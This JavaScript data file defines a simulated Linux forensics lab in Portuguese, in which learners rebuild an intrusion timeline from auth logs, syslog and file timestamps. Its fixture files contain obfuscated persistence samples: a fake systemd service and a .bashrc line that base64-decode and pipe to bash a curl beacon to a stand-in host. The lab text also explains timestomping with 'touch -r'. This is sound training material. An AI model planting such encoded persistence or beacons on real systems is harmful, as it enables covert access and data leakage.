/* Cyber Visual — data/labs/forense-linha-tempo.js
   Análise de malware e forense, lab 3: linha do tempo forense (auth.log, logs compactados com zgrep, find -newermt
   e -newerct, stat com as datas MAC, timestomping e o log do cron). Usa js/forense.js: cada arquivo traz as quatro
   datas em "ts" (m = modificação, a = acesso, c = mudança/ctime, b = criação/birth), no fuso -0300.
   Formato: ver data/labs/terminal.js. */
window.LABS = window.LABS || [];
(function () {
  /* syslog: o cron roda o binário a cada 10 minutos desde 23:00 (mais as tarefas normais do sistema) */
  const L = ['Dec  2 22:17:01 srv-app CRON[40011]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)', 'Dec  2 22:50:01 srv-app CRON[40501]: (root) CMD (command -v debian-sa1 > /dev/null && debian-sa1 1 1)'];
  let pid = 40602;
  for (let m = 23 * 60; m <= 24 * 60 + 9 * 60 + 10; m += 10) {
    const d = m >= 1440 ? 3 : 2, h = Math.floor(m / 60) % 24, mi = m % 60, hh = String(h).padStart(2, '0') + ':' + String(mi).padStart(2, '0');
    L.push(`Dec  ${d} ${hh}:01 srv-app CRON[${pid}]: (root) CMD (/usr/local/sbin/snapd-helper --sync >/dev/null 2>&1)`);
    if (mi === 0 && h === 2) L.push(`Dec  3 02:17:01 srv-app CRON[${pid + 3}]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)`);
    pid += 7;
  }
  /* o serviço falso que o invasor criou às 22:56:48 (o lab 4 abre o conteúdo dele) */
  L.splice(2, 0, 'Dec  2 22:56:52 srv-app systemd[1]: Reloading.', 'Dec  2 22:56:52 srv-app systemd[1]: Started snapd-metrics.service - Snap Daemon Metrics.');
  L.push('Dec  3 08:02:11 srv-app systemd-logind[612]: New session 88 of user lia.');
  const SYSLOG = L.join('\n') + '\n';
  /* as outras duas persistências (o mesmo conteúdo do lab 4, forense-ofuscacao.js) */
  const B64_SVC = 'IyEvYmluL2Jhc2gKIyBzbmFwZCBtZXRyaWNzCkg9JChlY2hvIDcyNjU2YzYxNzkyZTYzNjQ2ZTJkNzU3MDY0NjE3NDY1MmU2NTc4NjE2ZDcwNmM2NTJlNmU2NTc0IHwgeHhkIC1yIC1wKQpQPTg0NDMKd2hpbGUgOjsgZG8KICBjdXJsIC1mc2sgImh0dHBzOi8vJEg6JFAvaGI/aD0kKGhvc3RuYW1lKSIgLW8gL2Rldi9udWxsCiAgc2xlZXAgMzAwCmRvbmUK';
  const B64_RC = 'WTNWeWJDQXRabk5ySUNKb2RIUndjem92TDNKbGJHRjVMbU5rYmkxMWNHUmhkR1V1WlhoaGJYQnNaUzV1WlhRNk9EUTBNeTlyUDNVOUpGVlRSVklpSUMxdklDOWtaWFl2Ym5Wc2JBbz0=';
  const BASHRC = '# ~/.bashrc: executed by bash(1) for non-login shells.\n\ncase $- in\n    *i*) ;;\n      *) return;;\nesac\n\nHISTCONTROL=ignoreboth\nshopt -s histappend\nHISTSIZE=1000\nHISTFILESIZE=2000\n\nalias ll=\'ls -alF\'\nalias la=\'ls -A\'\n\nif [ -f ~/.bash_aliases ]; then\n    . ~/.bash_aliases\nfi\n';
  const AUTH = [
    'Dec  2 22:38:51 srv-app sshd[40112]: Invalid user admin from 198.51.100.61 port 51022',
    'Dec  2 22:38:53 srv-app sshd[40112]: Failed password for invalid user admin from 198.51.100.61 port 51022 ssh2',
    'Dec  2 22:41:05 srv-app sshd[40150]: Failed password for suporte from 198.51.100.61 port 51190 ssh2',
    'Dec  2 22:43:17 srv-app sshd[40211]: Failed password for suporte from 198.51.100.61 port 51302 ssh2',
    'Dec  2 22:45:29 srv-app sshd[40290]: Failed password for suporte from 198.51.100.61 port 51417 ssh2',
    'Dec  2 22:46:50 srv-app sshd[40341]: Failed password for suporte from 198.51.100.61 port 51498 ssh2',
    'Dec  2 22:47:03 srv-app sshd[40388]: Accepted password for suporte from 198.51.100.61 port 51544 ssh2',
    'Dec  2 22:47:03 srv-app sshd[40388]: pam_unix(sshd:session): session opened for user suporte(uid=1001) by (uid=0)',
    'Dec  2 22:49:12 srv-app sudo:  suporte : TTY=pts/1 ; PWD=/home/suporte ; USER=root ; COMMAND=/bin/bash',
    'Dec  2 22:49:12 srv-app sudo: pam_unix(sudo:session): session opened for user root(uid=0) by suporte(uid=1001)',
    'Dec  2 23:04:38 srv-app sudo: pam_unix(sudo:session): session closed for user root',
    'Dec  2 23:04:40 srv-app sshd[40388]: pam_unix(sshd:session): session closed for user suporte',
    'Dec  3 08:02:11 srv-app sshd[41210]: Accepted publickey for lia from 10.0.20.15 port 50122 ssh2: ED25519 SHA256:q8Yt3Lm2Vx9Rk4Ws7Pd1Hn6Jc0Zb5Fa8Ge3Ku2No4Ti',
    'Dec  3 08:02:11 srv-app sshd[41210]: pam_unix(sshd:session): session opened for user lia(uid=1000) by (uid=0)'
  ].join('\n') + '\n';
  const AUTH1 = [
    'Nov 29 09:12:40 srv-app sshd[33021]: Accepted publickey for lia from 10.0.20.15 port 49811 ssh2: ED25519 SHA256:q8Yt3Lm2Vx9Rk4Ws7Pd1Hn6Jc0Zb5Fa8Ge3Ku2No4Ti',
    'Nov 29 09:12:40 srv-app sshd[33021]: pam_unix(sshd:session): session opened for user lia(uid=1000) by (uid=0)',
    'Nov 29 11:30:02 srv-app sshd[33021]: pam_unix(sshd:session): session closed for user lia',
    'Dec  1 14:05:13 srv-app sshd[37740]: Accepted password for suporte from 10.0.20.31 port 52210 ssh2',
    'Dec  1 14:05:13 srv-app sshd[37740]: pam_unix(sshd:session): session opened for user suporte(uid=1001) by (uid=0)',
    'Dec  1 14:22:47 srv-app sshd[37740]: pam_unix(sshd:session): session closed for user suporte'
  ].join('\n') + '\n';
  const AUTH2 = [
    'Nov 24 16:40:21 srv-app sshd[29310]: Accepted publickey for lia from 10.0.20.15 port 48120 ssh2: ED25519 SHA256:q8Yt3Lm2Vx9Rk4Ws7Pd1Hn6Jc0Zb5Fa8Ge3Ku2No4Ti',
    'Nov 25 03:12:08 srv-app sshd[29877]: Did not receive identification string from 198.51.100.61 port 44120',
    'Nov 25 03:12:15 srv-app sshd[29881]: Invalid user oracle from 198.51.100.61 port 44188',
    'Nov 25 03:12:17 srv-app sshd[29881]: Failed password for invalid user oracle from 198.51.100.61 port 44188 ssh2',
    'Nov 25 03:12:24 srv-app sshd[29890]: Invalid user test from 198.51.100.61 port 44251',
    'Nov 25 03:12:26 srv-app sshd[29890]: Failed password for invalid user test from 198.51.100.61 port 44251 ssh2',
    'Nov 25 03:12:33 srv-app sshd[29902]: Failed password for suporte from 198.51.100.61 port 44307 ssh2',
    'Nov 26 10:02:55 srv-app sshd[30411]: Accepted password for suporte from 10.0.20.31 port 50033 ssh2'
  ].join('\n') + '\n';
  window.LABS.push({
    id: 'forense-linha-tempo', mod: 'forense', n: 3, ic: 'clock',
    title: 'Linha do tempo forense',
    lede: 'O srv-app da Aurora Tech passou a fazer conexões estranhas de madrugada. Alguém entrou ontem à noite, virou root e apagou o próprio rastro no histórico. Reconstrua a ordem dos acontecimentos com os logs e as datas do sistema de arquivos, inclusive a que o invasor tentou falsificar.',
    min: 25, lvl: 'Avançado',
    cmds: ['grep', 'zgrep', 'sudo find / -newermt', 'sudo find / -newerct', 'stat', 'ls -l --full-time', 'cat'],
    cfg: {
      user: 'lia', host: 'srv-app', sudo: true, forense: true,
      users: {
        lia: { uid: 1000, groups: ['lia', 'adm', 'sudo'], home: '/home/lia' },
        suporte: { uid: 1001, groups: ['suporte', 'sudo'], home: '/home/suporte' },
        syslog: { uid: 104, groups: ['syslog', 'adm'], home: '/home/syslog' }
      },
      dirs: {
        '/usr/local/sbin': { owner: 'root', ts: { m: '2026-12-02 22:51:37.482913540', a: '2026-12-03 08:02:30.111204873', b: '2026-04-11 10:14:03.512770431' } },
        '/etc/systemd/system': { owner: 'root', ts: { m: '2026-12-02 22:56:48.902114775', b: '2026-04-11 10:14:03.512770431' } },
        '/etc/cron.d': { owner: 'root', ts: { m: '2026-12-02 22:53:02.118734520', a: '2026-12-03 09:10:01.004533812' } },
        '/var/log': { owner: 'root', group: 'syslog', mode: '775', ts: '2026-11-29 00:00:01.882104553' },
        '/home/suporte': { owner: 'suporte', mode: '750', ts: '2026-12-02 23:04:40.551277193' }
      },
      files: {
        '/var/log/auth.log': { c: AUTH, owner: 'syslog', group: 'adm', mode: '640', ts: { m: '2026-12-03 08:02:11.774310295', b: '2026-11-29 00:00:01.882104553' } },
        '/var/log/auth.log.1': { c: AUTH1, owner: 'syslog', group: 'adm', mode: '640', ts: { m: '2026-12-01 14:22:47.312877640', b: '2026-11-22 00:00:01.507719214', c: '2026-11-29 00:00:01.880551027' } },
        '/var/log/auth.log.2.gz': { gz: AUTH2, owner: 'syslog', group: 'adm', mode: '640', ts: { m: '2026-11-29 00:00:01.879004261', b: '2026-11-29 00:00:01.879004261' } },
        '/var/log/syslog': { c: SYSLOG, owner: 'syslog', group: 'adm', mode: '640', ts: { m: '2026-12-03 09:10:01.023881147', b: '2026-11-29 00:00:01.882104553' } },
        '/usr/bin/snap': { elf: { str: ['snapd 2.63', 'Go build ID'], pad: 4096 }, mode: '755', ts: '2024-04-08 15:21:44.000000000' },
        '/usr/local/sbin/snapd-helper': { elf: { str: ['UPX!', '$Info: This file is packed with the UPX executable packer $', 'CyberVisual: amostra didatica, sem codigo executavel'], pad: 6144 }, mode: '755',
          ts: { m: '2024-04-08 15:21:44.000000000', a: '2026-12-02 23:00:01.906247713', c: '2026-12-02 22:52:10.774102336', b: '2026-12-02 22:51:37.482913540' } },
        '/etc/cron.d/snapd-refresh': { c: '# atualizações do snap\n*/10 * * * * root /usr/local/sbin/snapd-helper --sync >/dev/null 2>&1\n', ts: { m: '2026-12-02 22:53:02.118734520', a: '2026-12-03 09:10:01.004533812', b: '2026-12-02 22:53:02.118734520' } },
        '/etc/cron.d/e2scrub_all': { c: '30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron\n', ts: '2025-03-10 11:02:19.000000000' },
        '/etc/cron.d/sysstat': { c: '5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1\n', ts: '2025-06-02 08:40:55.000000000' },
        '/home/suporte/.bash_history': { c: 'ls\ncd /var/www\ngit pull\nexit\n', owner: 'suporte', mode: '600', ts: { m: '2026-12-01 14:22:47.300418226', b: '2026-05-20 09:47:30.118204771' } },
        '/home/suporte/.bashrc': { c: BASHRC + `(echo ${B64_RC} | base64 -d | base64 -d | bash) >/dev/null 2>&1 &\n`, owner: 'suporte', mode: '644', ts: { m: '2026-12-02 22:58:15.330790126', b: '2026-05-20 09:31:12.640218305' } },
        '/etc/systemd/system/snapd-metrics.service': { c: `[Unit]\nDescription=Snap Daemon Metrics\nAfter=network-online.target\n\n[Service]\nType=simple\nExecStart=/bin/bash -c 'echo ${B64_SVC} | base64 -d | bash'\nRestart=always\nRestartSec=300\n\n[Install]\nWantedBy=multi-user.target\n`, ts: { m: '2026-12-02 22:56:48.902114775' } },
        '/etc/systemd/system/sshd.service': { c: '[Unit]\nDescription=OpenBSD Secure Shell server\nAfter=network.target auditd.service\n\n[Service]\nExecStartPre=/usr/sbin/sshd -t\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\nRestart=on-failure\n\n[Install]\nWantedBy=multi-user.target\n', ts: '2026-04-11 10:20:31.000000000' },
        '/root/.bash_history': { c: 'apt update\napt upgrade -y\nsystemctl restart nginx\n', mode: '600', ts: '2026-11-18 10:41:09.442718050' },
        '/home/lia/caso-0412/notas.txt': { c: 'Caso 0412 · srv-app · linha do tempo (horário de Brasília, -0300)\n\n- 22:47:03  ?\n- 22:49:12  ?\n- 22:51:37  ?\n- 22:53:02  ?\n- 22:56:48  ?\n- 22:58:15  ?\n- 23:00:01  ?\n', ts: '2026-12-03 08:05:40.310992114' }
      }
    },
    tasks: [
      { t: 'Quem entrou e de onde', sol: 'grep 198.51.100.61 /var/log/auth.log',
        d: 'Toda linha do tempo começa pela porta de entrada. O IP 198.51.100.61 apareceu no firewall; procure-o no log de autenticação: <code>grep 198.51.100.61 /var/log/auth.log</code> (você está no grupo <b>adm</b>, que lê os logs). Repare na sequência: senhas erradas para a conta <b>suporte</b> e, às <b>22:47:03</b>, um <code>Accepted password</code>. A senha fraca caiu por tentativa e erro.',
        hint: 'grep 198.51.100.61 /var/log/auth.log',
        ok: c => c.ok && /^grep\b/.test(c.line) && /Accepted password for suporte from 198\.51\.100\.61/.test(c.out) },
      { t: 'Os logs mais antigos', sol: 'zgrep 198.51.100.61 /var/log/auth.log.2.gz',
        d: 'O <b>logrotate</b> troca o log toda semana: o atual vira <code>auth.log.1</code> e os mais antigos são compactados (<code>auth.log.2.gz</code>). Um <code>grep</code> num .gz não acha nada, porque o texto está comprimido; use o <code>zgrep</code> (ou <code>zcat</code>): <code>zgrep 198.51.100.61 /var/log/auth.log.2.gz</code>. O mesmo IP fez um <b>reconhecimento</b> em 25/11, testando usuários comuns, uma semana antes do ataque.',
        hint: 'zgrep 198.51.100.61 /var/log/auth.log.2.gz',
        ok: c => c.ok && /^(zgrep|zcat)\b.*auth\.log\.2\.gz/.test(c.line) && /Nov 25 .*198\.51\.100\.61/.test(c.out) },
      { t: 'Virou root', sol: "grep 'sudo:' /var/log/auth.log",
        d: 'O que a conta fez depois de entrar? Comandos com sudo ficam registrados: <code>grep \'sudo:\' /var/log/auth.log</code>. Às <b>22:49:12</b> ela abriu um shell de root (<code>COMMAND=/bin/bash</code>). Daqui em diante, cada comando deixa de aparecer no log, e o histórico do root não registrou nada. Quando o atacante apaga o rastro, quem conta a história é o <b>sistema de arquivos</b>.',
        hint: "grep 'sudo:' /var/log/auth.log",
        ok: c => c.ok && /^grep\b/.test(c.line) && /COMMAND=\/bin\/bash/.test(c.out) },
      { t: 'O que mudou no disco', sol: "sudo find / -newermt '2026-12-02 22:47' -type f",
        d: 'Todo arquivo guarda datas: <b>modificação</b> (mtime, o conteúdo mudou), <b>acesso</b> (atime), <b>mudança</b> (ctime, o conteúdo ou os metadados mudaram) e, nos sistemas de arquivos atuais, <b>criação</b> (birth). Liste os arquivos modificados depois do login do invasor: <code>sudo find / -newermt \'2026-12-02 22:47\' -type f</code> (<code>-newermt</code> compara a mtime com uma data; <code>-newer ARQUIVO</code> compara com a de outro arquivo). Além dos logs e das suas próprias notas do caso, aparecem três arquivos de sistema alterados durante a sessão do invasor: um agendamento novo em <code>/etc/cron.d</code> (22:53), um serviço do systemd, o <code>snapd-metrics.service</code> (22:56), e o <code>.bashrc</code> da conta suporte (22:58). Anote os três na linha do tempo. Neste lab você segue o agendamento; o próximo lab abre o serviço e o .bashrc.',
        hint: "sudo find / -newermt '2026-12-02 22:47' -type f",
        ok: c => c.ok && /^(sudo )?find\b.*-(newer|newermt|mmin|mtime)\b/.test(c.line) && /\/etc\/cron\.d\/snapd-refresh/.test(c.out) },
      { t: 'O que o agendamento roda', sol: 'cat /etc/cron.d/snapd-refresh',
        d: 'Leia o agendamento: <code>cat /etc/cron.d/snapd-refresh</code>. A cada 10 minutos, como root, ele roda <code>/usr/local/sbin/snapd-helper</code>, um nome que imita o snap, o gerenciador de pacotes do Ubuntu. Estranho: o find anterior não listou esse binário como novo.',
        hint: 'cat /etc/cron.d/snapd-refresh',
        ok: c => c.ok && /^(sudo )?(cat|less|more|head|tail)\b.*snapd-refresh/.test(c.line) },
      { t: 'A data que mente', sol: 'stat /usr/local/sbin/snapd-helper',
        d: 'O <code>stat</code> mostra as quatro datas de um arquivo: <code>stat /usr/local/sbin/snapd-helper</code>. A modificação diz <b>abril de 2024</b>, igualzinha à do <code>/usr/bin/snap</code> (confira com <code>ls -l --full-time /usr/bin/snap</code>), mas o arquivo nasceu (<b>Birth</b>) ontem à noite. Isso é <b>timestomping</b>: com <code>touch -r /usr/bin/snap arquivo</code>, o invasor copiou as datas de outro arquivo para o seu se esconder numa busca por data. O <b>Change</b> (ctime) o <code>touch</code> não consegue voltar: ele marca o momento exato da falsificação.',
        hint: 'stat /usr/local/sbin/snapd-helper',
        ok: c => c.ok && /^(sudo )?stat\b.*snapd-helper/.test(c.line) && /Birth: 2026-12-02 22:51:37/.test(c.out) },
      { t: 'Buscar pela data que não mente', sol: "sudo find / -newerct '2026-12-02 22:47' -type f",
        d: 'Refaça a busca usando a <b>ctime</b> no lugar da mtime: <code>sudo find / -newerct \'2026-12-02 22:47\' -type f</code> (no <code>-newerXY</code>, X é a data do arquivo e Y a da referência; <code>c</code> é ctime e <code>t</code> quer dizer “uma data escrita por extenso”). Agora o <code>snapd-helper</code> aparece. Na investigação, desconfie da mtime e cruze sempre com ctime e birth.',
        hint: "sudo find / -newerct '2026-12-02 22:47' -type f",
        ok: c => c.ok && /^(sudo )?find\b.*-(newerc[mt]|newerB[mt]|cnewer|cmin|ctime)\b/.test(c.line) && /snapd-helper/.test(c.out) },
      { t: 'Quando a persistência começou', sol: 'grep snapd-helper /var/log/syslog',
        d: 'O cron registra cada execução no syslog: <code>grep snapd-helper /var/log/syslog</code>. A primeira foi às <b>23:00:01</b>, e desde então ele roda a cada 10 minutos, inclusive agora. Repare que o <b>Access</b> do binário no <code>stat</code> também marca 23:00:01, a primeira vez que alguém o leu para executar. O mesmo syslog registra, às 22:56:52, o <code>Started snapd-metrics.service</code>: o serviço criado às 22:56:48 já subiu na hora. Esta é a linha do tempo que os logs e o find mostram: 22:47 login, 22:49 root, 22:51 binário gravado, 22:52 datas falsificadas, 22:53 agendamento criado, 22:56 serviço criado e iniciado, 22:58 .bashrc alterado, 23:00 primeira execução do cron, 23:04 saída. O lab seguinte aprofunda no serviço e no .bashrc.',
        hint: 'grep snapd-helper /var/log/syslog',
        ok: c => c.ok && /^(sudo )?grep\b.*syslog/.test(c.line) && /Dec  2 23:00:01 .*snapd-helper/.test(c.out) },
      { t: 'Enviar a flag', sol: 'submit CV{22:51:37}', flag: true,
        d: 'A que horas (HH:MM:SS) o binário <code>snapd-helper</code> chegou de verdade ao disco? Envie: <code>submit CV{HH:MM:SS}</code>.',
        hint: 'É a hora da linha Birth no stat do snapd-helper.',
        ok: c => /^CV\{(2026-12-02[ T])?22:51:37(\.\d+)?\}$/i.test(c.flag) }
    ],
    end: 'Linha do tempo do caso 0412 (02/12, horário de Brasília): <b>25/11</b> reconhecimento do 198.51.100.61 (achado no log compactado); <b>22:41–22:46</b> senhas erradas para a conta suporte; <b>22:47:03</b> login com a senha certa; <b>22:49:12</b> sudo para um shell de root; <b>22:51:37</b> o binário snapd-helper é gravado (Birth); <b>22:52:10</b> as datas dele são falsificadas para abril de 2024 (Change); <b>22:53:02</b> o agendamento em /etc/cron.d é criado; <b>22:56:48</b> um serviço falso do systemd (snapd-metrics.service) é criado e sobe às 22:56:52; <b>22:58:15</b> o .bashrc da conta suporte é alterado; <b>23:00:01</b> primeira execução pelo cron; <b>23:04:40</b> fim da sessão. As datas MAC e os logs contaram o que o histórico apagado não contou. Antes de mexer em qualquer coisa numa investigação real, preserve as evidências (cópia do disco e dos logs, com hash), porque até ler um arquivo pode mudar a data de acesso. No próximo lab você abre o que esse invasor deixou codificado.'
  });
})();
